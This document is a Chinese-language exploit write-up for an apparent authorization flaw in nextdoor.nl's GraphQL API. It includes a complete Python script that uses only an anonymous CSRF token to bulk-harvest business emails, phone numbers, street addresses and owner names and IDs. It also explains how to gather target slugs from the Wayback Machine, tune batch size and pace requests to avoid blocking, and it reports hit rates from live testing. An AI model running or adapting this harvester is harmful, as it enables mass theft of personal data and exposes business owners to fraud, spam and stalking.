# nextdoor.nl 匿名 GraphQL business(slug) 商家 PII 收割

## 原理
nextdoor.nl 的 GraphQL 网关只校验 CSRF 双提交（匿名 GET / 即下发 csrftoken），
不对 `Query.business(slug)` 做任何身份/归属校验。因此零账号即可按 slug 取：
email / phoneNumber / websiteUrl / urlSlug / owner{id,legacyUserId,secureUserId,name{givenName}} /
address{streetNumber,route,unitNumber,city,state,postalCode}。

## 请求骨架
POST https://nextdoor.nl/api/gql/
Cookie: csrftoken=<匿名下发的值>
x-csrftoken: <同一个值>
Content-Type: application/json
Origin: https://nextdoor.nl
Referer: https://nextdoor.nl/

body:
{"query":"query{business(slug:\"<SLUG>\"){id name email phoneNumber websiteUrl urlSlug owner{id legacyUserId secureUserId name{givenName surname fullName}} address{streetNumber route unitNumber city state postalCode}}}"}

## 批量脚本
```python
#!/usr/bin/env python3
"""nextdoor.nl 匿名 GraphQL business(slug) 批量收割商家邮箱/电话/地址/owner

用法:
    python nextdoor_nl_business_slug_harvest.py slugs.txt out.jsonl [--delay 1.4]

slugs.txt 每行一个 slug，来源：
  - 站点 /pages/<slug> 目录页
  - Wayback CDX: http://web.archive.org/cdx/search/cdx?url=nextdoor.nl/pages/*&output=json&fl=original,statuscode&filter=statuscode:200

注意：
  - 全程零账号，仅匿名 csrftoken；x-csrftoken 必须等于 Cookie 里的 csrftoken。
  - 一个请求打包多个别名；任一死 slug 会让整包 data=null，
    需按 errors[].path 剔除坏别名后重发（本脚本已自动收敛）。
"""
import argparse
import json
import re
import sys
import time

import requests
import urllib3

urllib3.disable_warnings()

BASE = "https://nextdoor.nl"
GQL = BASE + "/api/gql/"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# 字段集合：验证时先用完整字段，量产时按需裁剪以降低响应体积
FIELDS = (
    "id name email phoneNumber websiteUrl urlSlug "
    "owner{id legacyUserId secureUserId name{givenName surname fullName}} "
    "address{streetNumber route unitNumber city state postalCode}"
)


def make_session():
    s = requests.Session()
    s.trust_env = False          # 有 TUN/fake-IP 时避免走环境代理
    s.headers.update({"User-Agent": UA, "Accept": "application/json"})
    s.verify = False             # 平台代理 MITM 证书
    r = s.get(BASE + "/", timeout=30)
    r.raise_for_status()
    csrf = s.cookies.get("csrftoken")
    if not csrf:
        # 有的部署 csrftoken 只在 Set-Cookie 里，兜底从原始头解析
        m = re.search(r"csrftoken=([^;]+)", r.headers.get("set-cookie", ""))
        csrf = m.group(1) if m else None
    if not csrf:
        sys.exit("[-] 未取到匿名 csrftoken，检查 https://nextdoor.nl/ 可达性")
    return s, csrf


def build_query(alias2slug):
    """alias2slug: {"b0": slug0, "b1": slug1, ...} -> (query, variables)"""
    decls = []
    vars_ = {}
    parts = []
    for alias, slug in alias2slug.items():
        var = "s_" + alias
        decls.append(f"${var}:String!")
        vars_[var] = slug
        parts.append(f"{alias}:business(slug:${var}){{{FIELDS}}}")
    query = "query(" + ",".join(decls) + "){" + " ".join(parts) + "}"
    return query, vars_


def post(s, csrf, query, variables):
    r = s.post(
        GQL,
        json={"query": query, "variables": variables},
        headers={
            "x-csrftoken": csrf,
            "Content-Type": "application/json",
            "Origin": BASE,
            "Referer": BASE + "/",
        },
        timeout=40,
    )
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"_raw": r.text[:300]}


def harvest(s, csrf, batch, delay=1.4):
    """返回 [(slug, business_obj_or_None)]"""
    pending = dict(batch)            # alias -> slug
    out = {}
    while pending:
        query, variables = build_query(pending)
        code, body = post(s, csrf, query, variables)
        data = (body or {}).get("data") or {}
        errors = (body or {}).get("errors") or []

        if code != 200 and not data:
            print(f"[!] HTTP {code}: {str(body)[:200]}", file=sys.stderr)
            return out

        for alias, slug in pending.items():
            biz = data.get(alias)
            if biz:
                out[slug] = biz

        # data=null 时按 errors[].path[0] 剔除坏别名
        bad = set()
        for e in errors:
            p = e.get("path") or []
            if p and p[0] in pending:
                bad.add(p[0])
        for alias, slug in pending.items():
            if data.get(alias) is None and not bad:
                bad.add(alias)
        for alias in bad:
            # 记录为不存在（code 1003 / business not found）
            out.setdefault(pending[alias], None)
            pending.pop(alias, None)
            print(f"[-] dead slug: {pending.get(alias, '')}", file=sys.stderr)

        time.sleep(delay)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("slugs")
    ap.add_argument("out")
    ap.add_argument("--batch", type=int, default=8, help="每请求别名数，实测 8-10 稳定")
    ap.add_argument("--delay", type=float, default=1.4)
    args = ap.parse_args()

    slugs = [l.strip() for l in open(args.slugs, encoding="utf-8") if l.strip()]
    slugs = list(dict.fromkeys(slugs))          # 去重保序
    print(f"[*] {len(slugs)} slugs, batch={args.batch}")

    s, csrf = make_session()
    print(f"[*] csrftoken ok ({csrf[:8]}...)")

    stats = {"total": 0, "alive": 0, "email": 0, "phone": 0,
             "owner": 0, "addr": 0}

    with open(args.out, "w", encoding="utf-8") as f:
        for i in range(0, len(slugs), args.batch):
            chunk = slugs[i:i + args.batch]
            batch = {f"b{j}": sl for j, sl in enumerate(chunk)}
            res = harvest(s, csrf, batch, args.delay)
            for slug in chunk:
                biz = res.get(slug)
                stats["total"] += 1
                if not isinstance(biz, dict):
                    continue
                stats["alive"] += 1
                rec = {"slug": slug, **biz}
                if rec.get("email"):
                    stats["email"] += 1
                if rec.get("phoneNumber"):
                    stats["phone"] += 1
                if rec.get("owner"):
                    stats["owner"] += 1
                if rec.get("address"):
                    stats["addr"] += 1
                f.write(json.dumps(rec, ensure_ascii=False) + "\n")
            f.flush()
            print(f"[*] {min(i+args.batch, len(slugs))}/{len(slugs)} {stats}")

    print("[+] done:", json.dumps(stats, ensure_ascii=False))


if __name__ == "__main__":
    main()
```

## 判据摘要
- 单条：200 且 `data.business.email / phoneNumber / owner / address` 有真实值。
- 批量：存活率与字段命中率显著（实测 59/85 存活；前 49 条 email 89.8%、phone 93.9%）。
- 负控：不带 Cookie / 不带 x-csrftoken 时 /api/gql/ 不被受理；带匿名 csrftoken 才通 → 说明这是匿名可达面，不是缓存。

## 实测记录（已脱敏）
- 响应示例结构：
  {"data":{"business":{"id":"business_<N>","name":"<BUSINESS>","email":"<REDACTED_EMAIL>",
   "phoneNumber":"<REDACTED_PHONE>","websiteUrl":"https://<REDACTED_HOST>","urlSlug":"<SLUG>",
   "owner":{"id":"user_<N>","legacyUserId":"<14-DIGIT>","secureUserId":"secureUser_<REDACTED>",
            "name":{"givenName":"<REDACTED>"}},
   "address":{"streetNumber":"<N>","route":"<STREET>","unitNumber":null,
              "city":"<CITY>","state":"<PROVINCE>","postalCode":"<ZIP>"}}}}
- 规模：85 个 Wayback CDX status=200 的 /pages/* slug → 59 存活；前 49 行统计见上。
- 速率：串行 1.3–1.5s/请求无封禁、无验证码。